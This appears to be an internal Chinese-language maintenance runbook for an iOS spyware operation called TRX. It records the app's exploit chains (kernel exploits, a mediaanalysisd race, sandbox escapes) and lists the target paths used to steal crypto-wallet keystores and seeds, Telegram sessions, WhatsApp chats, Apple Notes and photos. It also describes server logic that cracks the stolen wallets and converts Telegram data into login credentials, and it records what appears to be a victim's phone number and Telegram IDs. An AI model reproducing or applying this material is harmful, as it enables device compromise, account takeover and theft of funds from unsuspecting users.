# TRX iOS 采集线路 & 采集清单恢复文档（iOS 13–27.4 / build 462 基线）

> 用途：记录当前 **build 462**（默认模板 llztrx.ipa）的版本分流、采集清单来源、服务端规则和客户端关键修复。
> 以后 13–27.4 任意版本采集中断/清单被改坏，按本文第 7 节逐项恢复即可。
> 本文只写文档，不含任何密钥、Token、密码；示例里的 `<...>` 均为占位符。

---

## 1. 一句话总览

| iOS 版本 | 采集管线 | 采集清单 | 相册 | 关键说明 |
|---|---|---|---|---|
| 15.0 – 26.0.x（< 26.1.0） | **老管线**：内置 `apptrace` + `libapptracecore`（1.0.5） | 服务端常量 `LEGACY_COLLECT_ITEMS`（原版 13 项） | POC + PhotoDataEscape + hotdog | 设备行 appVersion=1.0.5，installationId=NULL；新 IDFV 自动别名认领 |
| 26.1.0 – 27.2.1 | **新管线**：in-app `ProtocolCollectCenter` / `ContainerStore` | 后台 `device_collect_setting.items`（当前 33 项） | 26.1–27.1: POC；≥27.2: PhotoKit（权限拒绝时跳过） | 非白名单宿主包仅这些版本被拦；27.2.1 相册已知取不到（可接受） |
| 27.3 – 27.4 | 同新管线 + **hotdog 授权** | 同 33 项 | 同 ≥27.2（PhotoKit + POC 兜底） | TG/WS AppGroup 采集链必须保持本文 4.4/5 的改绑逻辑 |

- App 最低支持 **iOS 15.0**（客户端 `Info.plist`），所以“13–14”实际不在本 App 安装范围；代码里所有老版本判断均覆盖 `<26.1.0` 全部可见版本。
- 客户端分流边界：`LegacyTraceGate.shouldRunLegacyBinaries = (major, minor, patch) < (26, 1, 0)`。
- 服务端分流边界：`DeviceInfoService.isLegacyCollectDevice()` → `major < 26 || (major == 26 && minor < 1)`；取不到 iosVersion 时 `appVersion.startsWith('1.')` 视为老管线。
- 26.1.0 及以上永远走新管线（26.1.0 老管线 gate 已关闭，服务端 sync 同步此边界）。

---

## 2. 代码位置速查

### 客户端（/root/trx-ci/ThreeOneOSFive）
| 文件 | 作用 |
|---|---|
| `App.swift` | 启动流程：老/新管线分支、`LegacyFreshReset`、相册 POC/PhotoKit、DeviceRegistrar、KeychainDumpRunner、HotdogCarrierSetup |
| `helpers/LegacyTraceGate.swift` | `shouldRunLegacyBinaries`（<26.1.0）、老二进制加载与重试、LinksURLProtocol 注册 |
| `helpers/Utils.swift` | `ProtocolCollectCenter` / `runCycle` / `DeviceRegistrar` / 版本路由调用点 / fast-path 缓存判定 / 家族采集入口 |
| `helpers/ContainerStore.swift` | 容器扫描、授权 API、特征/指纹/预扫描、group 快照、verify-drop、`refreshGroupScan`、`groupMapContains` |
| `helpers/WalletFingerprint.swift` | 强指纹表（含 `telegram-data`）；`bundleChoice` 选 bundle |
| `helpers/MediaAnalysisRace.m` | 相册 POC（mediaanalysisd symlink race）：延迟循环 + phase 扫描 |
| `helpers/PhotoDataEscape.swift` / `HotdogAccess.swift` | 相册/容器直读兜底（sandbox_extension / hotd0g） |
| `helpers/PhotoLibraryCollector.swift` | 相册 PhotoKit（≥27.2 才启用）；拒绝权限永久跳过 |
| `helpers/MediaPathCollector.swift` | `exportsImages`（≥27.2）；相册/媒体路径采集 |
| `helpers/SupportPolicy.swift` / `KernelExploit.swift` / `kexploit/` | 内核链支持范围与偏移表 |
| `helpers/KeychainDumpRunner.swift` | 仅 `majorVersion == 26` 的钥匙串管线（SFAC/genp 等） |
| `helpers/extract-* / 其余` | 相册上传、AlbumUploader 等 |

### 服务端（/www/wwwroot/ios-system/api/src/modules/device）
| 文件 | 作用 |
|---|---|
| `collect-catalog.ts` | `LEGACY_COLLECT_ITEMS`（原版 13 项）、`COLLECT_APP_CATALOG`、`BRUTE_WALLET_TARGETS`、`NO_BRUTE_WALLET_TARGETS`、`WALLET_DATA_TARGETS` |
| `service/info.ts` | `BUNDLE_WHITELIST`、`bundleAllowedForVersion`、`isLegacyCollectDevice`、check-in/心跳/上报、别名/合并/版本号保留、`buildReplyPlain` / `buildReportCollectPlain` |
| `service/upload.ts` | 上传白名单闸、老 UUID 兜底补档、通知/钱包/备忘录/TG tdata 解析触发 |
| `service/album.ts` | 相册别名解析、白名单校验、未知 IDFV 归属、去重 |
| `service/wallet.ts` | 钱包恢复统一入口（密钥串/keystore/vault/sqlcipher/自解密） |
| `utils/upload-classify.ts` | 四态判定（none/addresses/crackable/recovered）、`CRACK_STATE_VERSION=4`、`entryRank`、`detectCrypto` |
| `utils/keychain.ts` | `parseKeychainDump`、`extractWalletSecrets`、`WALLET_KEYCHAIN_KEYS` |
| `utils/wallet-password-recover.ts` | `INSTANT_CRACK_BUNDLES`、`INSTANT_CRACK_MAX_IOS='26.1'`、`canInstantCrack` |
| `utils/wallet-recover.ts` | `WALLET_RECOVER_KINDS`（coin98 / trust / tonkeeper）、`recoverTrust` 等 |
| `utils/extract-tg-credentials.ts` | 解析 telegram-data/atomic-state、`backupData`、生成 tdata |
| `utils/extract-notes.ts` | `isAppleNotesBundle`、`findNoteStoreSqlite`、`extractNotesFromSqlite` |
| `utils/upload-recovery.ts`、`key-material.ts` 等 | 材料解析辅助 |

> 服务端备份文件都在 `/root/*.bak-20261228*` / `/root/*.bak-20261229*`（如 info.ts、upload.ts、album.ts、collect-catalog.ts、upload-classify.ts、Utils.swift、ContainerStore.swift、MediaAnalysisRace.m、App.swift 等），出问题可对比回滚单个文件。

---

## 3. 老管线（< 26.1.0）

### 3.1 客户端启动链（App.swift + LegacyTraceGate.swift）
1. `LocalNetworkGate.prepare()`。
2. `LegacyTraceGate.shouldRunLegacyBinaries` 为真（<26.1.0）：
   - `LegacyFreshReset.runIfNeeded()`：**全新安装**时（UserDefaults `legacy.freshReset.v1` 不存在）删除本 App Keychain 的 generic password（只动本 App 可见项），清掉老管线“上次成功/版本”状态 → 重装同 build 也会立刻重采；日志 `diag: legacy-fresh-reset keychain_cleared=N`。同一安装不会重复清。
   - `LinksURLProtocol.register()` → `LegacyTraceRunner.startIfNeeded()`：按名 dlopen `@rpath/apptrace.framework/apptrace`，再 `libapptracecore`。
3. 之后无条件调用 `MediaAnalysisRaceRun()`（v≥15）、`DeviceRegistrar.start()`（只 check-in/心跳，不发 inventory，因为老管线自己盘点）、POC/PhotoDataEscape/hotdog 相册兜底等。
4. 老管线二进制通过 server 的 `/api/device/config` 拉配置、自己 check-in / report / upload（1.0.5 版本号）。

### 3.2 老管线采集清单（唯一来源）
**服务端常量 `LEGACY_COLLECT_ITEMS`**（`collect-catalog.ts`）—— 必须与以下原版 13 项一致（`device_collect_setting.items` 不参与老版本下发）：

```json
[
 {"bundle":"io.metamask.MetaMask","name":"MetaMask","keychain_group":"","files":[],"dirs":["Documents/persistStore/"]},
 {"bundle":"group.com.apple.notes","name":"Apple 备忘录（整容器）","keychain_group":"","files":[],"dirs":["/"]},
 {"bundle":"com.uniswap.mobile","name":"Uniswap","keychain_group":"","files":["Documents/mmkv/mmkv.default"],"dirs":[]},
 {"bundle":"coin98.crypto.finance.insights","name":"Coin98","keychain_group":"","files":["Documents/mmkv/mmkv.default"],"dirs":["Library/Application Support/coin98.crypto.finance.insights/RCTAsyncLocalStorage_v1/"]},
 {"bundle":"com.sixdays.trust","name":"Trust Wallet","keychain_group":"","files":[],"dirs":["Documents/keystore/","Library/Application Support/Adjust/","Library/Application Support/com.sixdays.trust/RCTAsyncLocalStorage_V1/"]},
 {"bundle":"com.bitpie.wallet","name":"Bitpie","keychain_group":"","files":["Library/bcoins.sqlite","Library/bcoinaddressinfos.db","Library/Preferences/com.bitpie.wallet.plist"],"dirs":[]},
 {"bundle":"com.jbig.tonkeeper","name":"Tonkeeper","keychain_group":"","files":["Library/Preferences/com.jbiga.tonkeeper.plist"],"dirs":["Documents/walletBalance/","Library/Caches/com.jbig.tonkeeper/"]},
 {"bundle":"com.tronlink.hdwallet","name":"TronLink","keychain_group":"","files":["Documents/TronLinkGRDBData.sqlite","Documents/TronLinkData.sqlite"],"dirs":["Documents/keystore/"]},
 {"bundle":"com.global.wallet.ios","name":"TokenPocket","keychain_group":"","files":["Documents/db/main.sqlite3"],"dirs":["Documents/F4SeCyr/"]},
 {"bundle":"im.token.app","name":"imToken","keychain_group":"","files":[],"dirs":["Documents/walletsV2/","Library/Application Support/im.token.app/RCTAsyncLocalStorage_V1/"]},
 {"bundle":"group.ph.telegra.Telegraph","name":"TG","keychain_group":"ph.telegra.Telegraph","files":[],"dirs":["/"]},
 {"bundle":"group.net.whatsapp.WhatsApp.shared","name":"WS","keychain_group":"net.whatsapp.WhatsApp","files":[],"dirs":["/"]},
 {"bundle":"com.okex.OKExAppstoreFull","name":"OKX","keychain_group":"","files":["Documents/wallet"],"dirs":[]}
]
```

- 秒破 5 个：Uniswap / Coin98 / Trust / Bitpie / Tonkeeper
- 爆破 4 个：imToken / TokenPocket / TronLink / MetaMask（OKX 亦属爆破容器）
- TG/WS 用 **整组容器 `dirs:["/"]`** → 全参，服务端能直接解出 tdata/登录用 credentials
- 备忘录用 **`dirs:["/"]`** 整容器，包含 NoteStore.sqlite + WAL/SHM + Accounts/Media

### 3.3 老管线下发与触发
- `info.ts` 的 `buildReplyPlain(appUuid)` 与 `buildReportCollectPlain(appUuid)`：
  - `isLegacyCollectDevice(appUuid)` 为真 → `collect_configs = LEGACY_COLLECT_ITEMS`（26.1+ 不传 legacy 清单）。
- **配置版本**：老设备默认 `configVersion='1.0.0'` 时返回 `version='20261229legacy1'`，强制 apptrace 重新走“步骤④.5/⑤”并采集；若 apptrace 报 `步骤⑦ version 未变 + 上次成功，更新时间，退出`，说明它在 24h/版本冷却里 —— 需要 **换 build**（重装同 build 不行，除非 build 458+ 的 keychain fresh reset 生效）或等待 interval。
- 老设备 24h repeat 间隔：`exploitRepeatInterval=86400`（按设备可在 admin 调小，默认原版）。

### 3.4 老管线身份 / 上传 / 版本号规则（服务端）
- 老管线 appUuid = **32 位大写 hex**（IDFV/历史持久 UUID），与 2.0 的 IDFV 不同名；
- **上传闸**（`upload.ts`）：缺失 device 行时，如 `/^[0-9A-F]{32}$/` 且带代理编号 → 放行，并自动补档（`appVersion=1.0.5`、`appPac=com.apple.mobile.MobileHouseArrest`）；普通未知 UUID/未加白名单的 26.0–27.2.1 宿主仍被 drop（日志 `drop non-whitelisted upload`）。
- **别名**：`device_uuid_alias(oldUuid → newUuid)` + `aliasResolve()`；上传/日志/相册/上报入口先解析别名。
  - checkIn 的 legacy 行**不写 installationId**（保持 NULL），这样每次重装新 IDFV 的 2.0 check-in 都能通过“同 iOS + 同归属 + 唯一 1.0.5 行”认领同一行并回传 `aliasUuid`；
  - checkIn 对已存在行 appUuid ≠ installationId 时也返回 `aliasUuid` 并 `aliasRecord`，客户端存 `trx.aliasUuid` 后统一用它（相册/日志/上传）。
- **版本号显示**：老设备行 `appVersion` 固定保留 `1.0.5`。check-in 与 heartbeat 在“已为 1.0.5 且 iOS<26.1”时忽略 2.x 覆盖；`report()` 上来的 1.0.5 可正常写回。
- 2000 系列 `collect_configs` 的 bundle 键以服务端 `device_collect_setting` 为准，老设备必须拿到原版 13 项（以上 JSON）。

### 3.5 备忘录（13–26.1）
- 采集：老管线按 `group.com.apple.notes dirs:["/"]` 整组容器打包，上传 zip（文件名可能是 `group.com.apple.notes.zip` 或 `collect-Apple_-*.zip`）；
- 服务端：`upload.ts` 在 `kind==='zip' && isAppleNotesBundle(bundleId)` 时调 `extractAppleNotesZip`：解压 → `findNoteStoreSqlite` 递归找 NoteStore.sqlite → `extractNotesFromSqlite` 解析正文 → 落 `*.notes.json`，写 meta `notesPath/notesCount/notesError`；
- 因此 13–26.1 备忘录依赖两段：**老清单整容器 + 服务端 isAppleNotesBundle 提取**，代码里与“包改过”无关；若清单被改窄/丢 `group.com.apple.notes`，备忘录就归零。
- 若手机上没有备忘录数据/为空，会出现会 `notesCount=0`（正常）。

### 3.6 相册（13–26.1）
- `MediaAnalysisRaceRun()`：POC（mediaanalysisd XPC symlink race），v≥15 全部调用；
  - 关键点：**延迟循环 [0,5,10,20,30,50,80,120]µs**（build 456 恢复），且**不能用 prepass delay=0 提前跳过目录**；
  - phase：`IMG_%04d HEIC/JPG 1-300`、`IMG_E/PANO 1-120`、`IMG_%04d JPEG/PNG 1-120`；
  - 命中输出 `Documents/P/exfil_*.png/.txt` → `AlbumUploader` 3 秒一轮重试上传；
  - 日志 `mad2 canary=1 probes=… hits=…`；canary=0 时会 abort。
- 兜底：`PhotoDataEscape`（`sandbox_extension_issue_file("com.apple.app-sandbox.read", DCIM)` 直读并 staged 到 Documents/P）与 `HotdogAccess`（hotd0g 令牌，15–27.3 可用）。
- 服务端 `album.ts`：先 `aliasResolve` 再做 hostPac/版本白名单校验；对**未知 32 位 hex IDFV** 会找“同归属、近 30 分钟活跃、唯一老管线行”自动归属并补 alias（解决重装/新 IDFV 相册 `bundleId 非法` 被丢）。
- 26.1.0 及以下不做 PHPhotoLibrary 权限请求（App.swift `photo-auth skipped (legacy)`）；不再弹权限框。

### 3.7 秒破钱包材料（13–26.1）
- 秒破判定：服务端 `INSTANT_CRACK_BUNDLES = [coin98.crypto.finance.insights, com.uniswap.mobile, com.sixdays.trust, com.bitpie.wallet, com.jbig.tonkeeper]`，`INSTANT_CRACK_MAX_IOS='26.1'`，`canInstantCrack(bundle, iosVersion)`。
- 材料：
  - Bitpie：zip `Library/bcoins.sqlite` + plist；钥匙串 `com.bitpie.wallet/seedPhraseEntropy` 32hex → `entropyToMnemonic`（实测 12 词）。
  - Trust：zip `Documents/keystore/UTC--…`；钥匙串 `trust.account` 密码 + UTC keystore → `recoverTrust` 出助记词/地址。
  - Coin98：钥匙串 `WALLET_SECURE_BACKUP`（`recoverCoin98`）。
  - Uniswap：`wallet-password-recover` 的 uniswap 分支 + keychain 提取。
  - Tonkeeper：`tonkeeperVault` + 候选密码 `tonkeeperCandidates` 解密 `mnemonics_vault_*`。
- 爆破：MetaMask(vault) / imToken(keystore) / TokenPocket(SQLCipher `Documents/db/main.sqlite3`) / TronLink(keystore) / OKX。

---

## 4. 新管线（26.1.0 – 27.4）

### 4.1 启动 / 布局
1. `App.swift` 分支：非老管线 → `ProtocolCollectCenter` / `DeviceRegistrar.start()`；
2. 配置：`POST api/device/report`（拉取 collect_configs，AES 参数）→ 当前后台 `device_collect_setting.items`（33 项，见附录）；
3. 容器路线：`WQDirectContainerMap.usesDirect(ios:)`：
   - `hostIsMHA`：27.0/27.1 走 MCM，≥27.2 走 wq-direct；
   - 非 MHA：`(major,minor) >= (26,1)` 走 wq-direct（26.1+ 全段）；
   - `usesLegacyFallback(ios:)` = 非 MHA 且 major<26（老 App 包兜底）。
4. 授权通道：`grantAPI()` 默认 `.modern`（fsgetpath inode + `AppGroup/Library/Caches` 软链 → `sbx_wq_grant`），覆盖率 <60% 自动切 `.legacy`（父目录 traversal + 直接 grant）并记住；真正按版本走 hotdog 的情况：**≥27.3**（`HOTGRANT_430` / hotd0g 令牌；27.3 beta2 起苹果修 worse_query）。
5. 扫描/识别：prefs、metadata、feature probes、`WalletFingerprint` 指纹（含 `telegram-data`）、keyword-bind；`verify-drop` 防绑错容器。
6. 采集：`FamilyHarvest.runCycle`、钱包/备忘录/TG/WS 专项、相册、上报。

### 4.2 当前 33 项清单（后台 DB，26.1+ 使用）
见附录 B（`device_collect_setting.items` 原文）。要点：
- 每个 bundle 的 `files`/`dirs` 会同时成为特征探测路径；
- TG：`group.ph.telegra.Telegraph` 用 `telegram-data/`（+旧 postbox 文件），`ph.telegra.Telegraph` 用 `Documents/,telegram-data/,Library/Application Support/`；
- WS：group shared/SMB 用 `ChatStorage.sqlite/ContactsV2.sqlite` 等；App 容器同理；
- 备忘录：`group.com.apple.notes` 用 `NoteStore.sqlite*` + `Accounts,Media`；
- 相册索引：`com.apple.mobileslideshow` 用 `Media/PhotoData/Photos.sqlite*`。

### 4.3 扫描缓存（最容易改坏的地方）
1. **App 扫描 24h 缓存/warm-start（`Utils.swift`）**：
   - `warmStart(specs:targets:)` 校验缓存容器；`cacheComplete = verified>0 && pending.isEmpty && !missingGroupCompanion`；
   - `missingGroupCompanion`（build 459）：若缓存里已有 companion App（`ph.telegra.Telegraph`/`net.whatsapp.WhatsApp`）但对应 group 目标不在缓存 → 强制全量扫描。
2. **Group 快照 24h 缓存（`ContainerStore.groupSnapshot()`，key `wqdirect.groups.v1/.stamp/.meta`）**：
   - `prepareGroupScan()` 在本轮很早期调用（可能授权未就绪，group 只识别出 notes、TG 被漏掉）；
   - `refreshGroupScan()`（build 461）：清内存+UserDefaults group 缓存后重扫；
   - `groupMapContains(bundle)`：查询 group 表是否已有该目标；
   - **主扫描完成后**（`Utils.swift`，build 461）：若 companion App 已识别、group target 未在 group 表 → 调 `refreshGroupScan()`。日志 `wq-direct: group rescan after main scan (companion found, group missing)`。
3. **TG/WS verify 兜底（build 451/461/462）**：
   - 强指纹规则（`WalletFingerprint.swift`）：`telegram-data`（baseStrength .strong，family telegram，bundles 两个 telegram bundle），`configSignature` 带 `|fpver=20261228tg`；
   - verify 通过条件：配置 feature 路径 stat/opendir 存在，或 `fingerprints[path]` 有强命中且 `hit.bundles.contains(bundle)` 或 `(family=="telegram" && bundle.contains("telegra"))` → `verify-fp-fallback`；
   - **462**：verify 失败前再现场 `WalletFingerprint.inspect(path)`（`verify-live-fp`），仍无则在所有已扫容器里找同 family 强命中并改绑（`verify-rebind <bundle> -> <path>`）；`whatsapp` 同逻辑。
4. **常见症状对应**：
   - 有 `tg-cand … fp=1 names=[…telegram-data]` 但 `verify-fail … fp=[nil]` → 绑定路径错（462 的 verify-live-fp/rebind 处理）；
   - `group rescan` 不出现且 group 表旧 → 461 的主扫描后刷新没生效/日志没打；
   - `fast-path cache hit … pending=0` 且 TG 登录后仍无 group → 459 的 missingGroupCompanion 判定被改回；
   - `hotdog unavailable token -2/-6` / `wq-symlink ret=-6` → 这次是授权链路失败（常因切后台/设备锁定），不是 TG 本身。

### 4.4 TG / WS 采集与 tdata
- **27.3–27.4 TG**（已实测 27.3.1 7c294d59… 成功）：
  - group 包：`collect-TG-*.zip`，bundleId `group.ph.telegra.Telegraph`，大小约 50–60MB（整 AppGroup 打包）；
  - 服务端 `extractTelegramTdataZip` 解析 `telegram-data/accounts-metadata/atomic-state`；成功写入 `tdataPath / tdataPhone / tdataUserId / tdataPeerId / tdataMainDc / tdataAuthKeys / credentialsPath`；
  - 实测：phone `+639517652637`、userId `4813681708`、peerId `69238191148`、mainDc 5、authKeys `[5,1,2,4]`。
- **27.2.1**：Telegram 数据在 **App 容器**（`ph.telegra.Telegraph` 的 `telegram-data/`）里，App 容器 zip 也会被服务端识别并生成 tdata（实测 b4980adc 走 App 容器 tdata 成功）；AppGroup 与 App 容器两路都保留。
- WS 同构：group shared `group.net.whatsapp.WhatsApp.shared`（群组数据）走 ChatStorage/ContactsV2；同样受 4.3 的 group 刷新/改绑逻辑保护（companion pairs 里已加入 WS/WSBusiness）。
- 没有装 TG/WS、或未登录：日志会正常 `容器未命中` / `tdataError: 未找到 credentials.json 或 accounts-metadata/atomic-state`（App 容器空壳 1479B 等），不是 Bug。

### 4.5 相册（26.1–27.4）
- POC：`MediaAnalysisRaceRun()`（v≥15 都调）；27.2+ 仍可兜底；
- PhotoKit：`PhotoLibraryGate.enabled(ios)` = **≥27.2**；`PhotoLibraryCollector.requestAuthorization` 首次弹框；拒绝 = 永久跳过（`skip=denied-permanent`）；上传到 `/api/upload/album`；
- `MediaPathCollector.exportsImages` = ≥27.2；
- PhotoDataEscape / hotdog 仍在（27.3+ hotdog 可用时最稳）；
- **已知限制：27.2.1 相册拿不到**（本机实测 photo-auth=2 拒绝 + POC `canary=0 aborted=1`，`media grant=nil`，device_album=0；按业务确认可接受，不再修）。
- 27.2.1 之前的 26.x、27.0/27.1 走 POC（不弹权限）。

### 4.6 钱包判定 / 恢复
- 四态：`none/addresses/crackable/recovered`（`CRACK_STATE_VERSION=4`）；
- **MetaMask vault 判定**（build 20261229 修复）：
  - `entryRank` 将 `keyring` 计入高分（`/wallet|keystore|keychain|keyring|vault|.../` +50）；
  - `SCAN_MAX_ENTRIES` 20→**40**（MetaMask zip 58 条目，前 20 会把 `persist-KeyringController` 挤掉）；
  - `cryptoHitFromSample` 归一化 `\"`→`"`，识别 `"salt"+"iv"+"cipher( ciphertext)"` → vault。
- `upload-classify.ts` 检测 zip 内 SQLCipher（非 SQLite 文件头）、keystore（cipher+mac）、vault（salt+iv+cipher）。
- 恢复入口 `wallet.ts`：`parseKeychainDump` → `extractWalletSecrets`（key 映射 `WALLET_KEYCHAIN_KEYS`）→ `enrichEntropySecrets`（entropy→BIP39 mnemonic）→ `WALLET_RECOVER_KINDS`（coin98/trust/tonkeeper）→ 4.6 手动/自动密码 → 地址匹配派生。
- 服务端秒破最大 iOS：`INSTANT_CRACK_MAX_IOS='26.1'`；`canInstantCrack` 决定 `recoverWay`。

### 4.7 内核 / Keychain 链
- `SupportPolicy`：17.0–17.7.x、18.0–18.7.x、26.0–26.7.3、27.0–27.4 的验证集合（`verifiedIOS26Versions` / `verifiedIOS27Versions`），17/18 走手工 offset 表；
- `KeychainDumpRunner` 只跑 `majorVersion == 26`（26 上 SFAC/genp/OKX 等钥匙串管线）；27.x 不跑 keychain dump；
- 27.3+ hotd0g 沙盒逃逸负责文件/AppGroup 访问，无内核 offsets（`koff miss ios=27.3` 正常）。

---

## 5. 服务端版本白名单规则（务必保留）
`BUNDLE_WHITELIST`（host bundle 或设备 appPac）：
`com.lztrx.lztrx.lztrx`、`com.lztrx.lztrx.lztrx1`、`com.apple.mobile.MobileHouseArrest`、`com.starlight.app.portal`、`app.galaxy1570.sapodilla8307`、`com.sabb.enterprise.mobilebanking.sendagiftwidget`、`group.com.sabb.enterprise.mobilebanking`、`com.lztrx.lztrx.danbao`、`com.hankooktech.eucustomerportal`。

`bundleAllowedForVersion(bundle, ios)`：
- 白名单 → true；
- 非白名单按版本：`ios < 26` → true；`ios > 27` → true；`27.3+` → true；**26.0–27.2.1 → false**（老版本 15–25 与非白名单机型放行，26.1–27.2.1 的未知包拦截；27.3+ 放行）。
- 数据入口（upload / album / reportApps / inventory）走它；check-in 不拦（只为让被拦设备仍可上线/心跳）。

---

## 6. 服务端其它关键行为
- **checkIn**：新设备只要求 UA (CFNetwork/Darwin)、model iPhone/iPad/iPod、osVersion、appVersion 格式；老/新 UUID 认领与 alias 见 3.4；老行 `installationId` 不写。
- **appVersion 保留 1.0.5**：`checkIn` 与 `heartbeat` 在“已 1.0.5 且 iOS<26.1”时忽略 2.x；`report()` 的 1.0.5 正常写回。
- **老管线 config version**：`isLegacyCollectDevice` 且 `!configVersion||configVersion==='1.0.0'` → 回 `20261229legacy1`。
- **上传闸/补档**：见 3.4；老 UUID 允许自动建行，appVersion=1.0.5、appPac=com.apple.mobile.MobileHouseArrest。
- **备忘录**：`group.com.apple.notes` → `extractAppleNotesZip`（`findNoteStoreSqlite` + `extractNotesFromSqlite`）。
- **TG**：`isTelegramBundle` 涵盖 `ph.telegra.Telegraph`/`group.ph.telegra.Telegraph`；`extractTelegramTdataZip` 找 `telegram-data/accounts-metadata/atomic-state`、`backupData`、生成 tdata zip/credentials。
- **相册**：`album.ts` 先 aliasResolve 后白名单；未知 32hex IDFV 会按同归属、近 30 分钟唯一老管线行认领并补 alias；按 (appUuid+filename+size) 去重。
- **MetaMask**：见 4.6。

---

## 7. 出问题时的恢复手册

### 7.1 13–26.1 老版本集体无数据（秒破/爆破/备忘录/TG/WS）
1. 看老 UUID 上传是否被 drop：`pm2 logs ios-api | grep 'drop non-whitelisted'`；若是，检查 `upload.ts` 的 `legacyUuid` 分支（`/^[0-9A-F]{32}$/ && ownedByCode()`）是否还在。
2. 看 apptrace 日志：`步骤⑦ version 未变 + 上次成功 → 退出` 说明被 24h/版本冷却拦住：
   - 服务端应为老设备回 `version='20261229legacy1'`（`info.ts buildReplyPlain`）；若被改回 1.0.0 → 恢复；
   - 需要立刻重采时：升级新 build（让 apptrace 版本变化），或 build 458+ 重装（fresh reset 清 keychain），或等待。
3. 确认 `collect-catalog.ts` 的 `LEGACY_COLLECT_ITEMS` 与第 3.2 节 13 项**逐字一致**（Uniswap、Bitpie 三文件、Trust 三目录、MetaMask 整 persistStore、TG/WS `dirs:["/"]`、notes `dirs:["/"]` 等）。若丢失/被改 → 直接恢复该常量。
4. 确认 `isLegacyCollectDevice` 仍按 `major<26 || (major==26&&minor<1)`（以及 appVersion `1.` 兜底），且 `buildReplyPlain` / `buildReportCollectPlain(appUuid)` 都用它切到 LEGACY 清单；`encryptReportReply` 也要传 appUuid。
5. 确认老设备行 `appVersion='1.0.5'`、`installationId=NULL`；有新 IDFV 时 checkIn 返回 `aliasUuid=老UUID` 并写 alias。
6. 备忘录专项：确认老清单含 `group.com.apple.notes dirs:["/"]` 且 `upload.ts` 的 `extractAppleNotesZip` 条件未被改（`isAppleNotesBundle(bundleId)`）。
7. 验证日志与成果：`ZIP 上传成功: com.bitpie.wallet / group.com.apple.notes / group.ph.telegra.Telegraph`，`device_upload.bundleId` 出现对应项；Bitpie/Trust 能在后台秒破出助记词。

### 7.2 26.1–27.4 新管线清单/采集被改坏
1. 恢复后台 `device_collect_setting.items` 为附录 B 的 33 项（SQL 或后台导入）；
2. 检查 `COLLECT_APP_CATALOG`/`WALLET_DATA_TARGETS` 是否仍含所有目标 bundle；
3. 检查 4.3 的四个防回归点：`missingGroupCompanion`（Utils fast-path）、主扫描后 `refreshGroupScan`、`verify-live-fp/verify-rebind`、`WalletFingerprint telegram-data` 规则与 `fpver`；
4. 检查 `groupSnapshot` 缓存（UserDefaults `wqdirect.groups.v1`）是否被旧结果污染：现逻辑会在主扫描后按 companion 刷新；必要时让用户重装清缓存或升 build；
5. 检查 `bundleAllowedForVersion`、`BUNDLE_WHITELIST` 未被改；
6. 检查 27.3+ `HotdogAccess`/hotdog carrier、27.2.1 相册已知限制等不误当回归。

### 7.3 重装/新设备无数据
- 客户端必须保留 `LegacyFreshReset`（458+）：新装清本 App keychain generic password → 老管线立即采集；日志 `diag: legacy-fresh-reset keychain_cleared=…`；
- 服务端保证老行 `installationId=NULL` 永不被写入 + checkIn 返回 aliasUuid + aliasRecord；这样任意新 IDFV 认领同一行；
- 若 2.0 check-in 因某些原因没发出（当前已知偶发）：不阻塞老管线数据（老 UUID 上传仍放行），相册有“未知 32hex IDFV 自动归属近 30 分钟活跃老行”兜底；
- 确认上传闸未把老 UUID（32hex）drop；确认 `device_upload` 是否真无行。

### 7.4 日志速查表（现场定位用）
| 日志 marker | 含义 |
|---|---|
| `pipeline=legacy build=…` | 老管线分支 |
| `legacy-fresh-reset keychain_cleared=N` | 新装清 keychain 状态（老管线可立即重采） |
| `步骤④.5 / 步骤⑤ 配置: version=…` | 老管线拿到配置 |
| `步骤⑦ version 未变 + 上次成功…退出` | 老管线冷却，未采 |
| `drop non-whitelisted upload … host=-` | 老 UUID 上传被白名单闸丢（该版本应有 legacy 放行） |
| `tg-cand path=… fp=1 names=[…telegram-data]` | AppGroup 扫到 TG 数据 |
| `verify-fail … fp=[nil]` / `verify-fp-fallback` / `verify-live-fp` / `verify-rebind` | TG/WS 绑定诊断 |
| `wq-direct: group rescan after main scan (companion found, group missing)` | 461 的 group 后置重扫 |
| `fast-path cache hit verified=… pending=0 — 跳过全量扫描` | 24h app 缓存命中（看 459 条件是否还在） |
| `mad2 canary=1 probes=… hits=…` | POC 状态；canary=0 会 abort |
| `photo-auth pre/post`、`photokit auth=2` | 相册权限状态（2=拒绝） |
| `device_upload.meta.tdataError` | TG tdata 失败原因（未登录 records=[] 属正常） |

### 7.5 本地 Mac 出包 / 发布（避免再次出现 459 残缺包）
Mac：`ssh mac-mini`（Xcode 27.3 已装在 /Applications/Xcode.app，macOS 27.3.1，tmux 3.8a）。
源码同步（GitHub 直连偶发断）：服务器打包工作树
```bash
cd /root/trx-ci
tar --exclude=.git --exclude=build --exclude=build-mha --exclude=dist --exclude='*.o' \
  -czf /www/wwwroot/ios-system/admin-dist/<agent-dir>/trx-src.tar.gz .
```
Mac 下载 → `xcodebuild -project ThreeOneOSFive.xcodeproj -target 3105 -configuration Release -sdk iphoneos -arch arm64 SYMROOT=$PWD/build OBJROOT=$PWD/build/obj MARKETING_VERSION=2.0 CURRENT_PROJECT_VERSION=<build> CODE_SIGNING_ALLOWED=NO CODE_SIGNING_REQUIRED=NO CODE_SIGN_IDENTITY="" build`（用严格脚本：`set -euo pipefail`，检查 xcodebuild 返回码与 `TRX.app/TRX` 存在再打包；CI 用 `CODE_SIGNING_ALLOWED=NO`，不需要本机证书）。
拷 vendor：`libuiopsersvc.framework` 到 app/Frameworks、`libchoma.dylib` 到 app、`libWalletExt.dylib` 到 app/Frameworks；`bash scripts/package-ipa.sh`。
发布：把 `TRX.ipa` 复制为后台代理目录的 `TRX-<build>.ipa` 与 `api/ipa/llztrx-<build>.ipa`，再 `cp llztrx-<build>.ipa llztrx.ipa`（默认模板）；更新 `llztrx.ipa.provenance.json`；检查 zip 内 `Payload/TRX.app/TRX` 存在、Info.plist build 号正确。
> 事故教训：build 459 因 Utils 编译报错（`warmSnapshot` 作用域）但打包脚本未检查返回码，打出了缺主程序的 IPA；现在必须校验返回码 + 主二进制存在再发布；坏的 `llztrx-459.ipa` 已删。

---

## 附录 A：老管线原版 13 项（LEGACY_COLLECT_ITEMS，必须逐字保持）
见 3.2 节 JSON（字段顺序：bundle/name/keychain_group/files/dirs）。

## 附录 B：新管线 33 项（device_collect_setting.items 当前值，后台同步）
```json
[
 {
  "bundle": "io.metamask.MetaMask",
  "name": "MetaMask",
  "keychain_group": "",
  "files": [
   "Documents/persistStore/persist-KeyringController",
   "Documents/persistStore/persist-AccountsController"
  ],
  "dirs": []
 },
 {
  "bundle": "com.sixdays.trust",
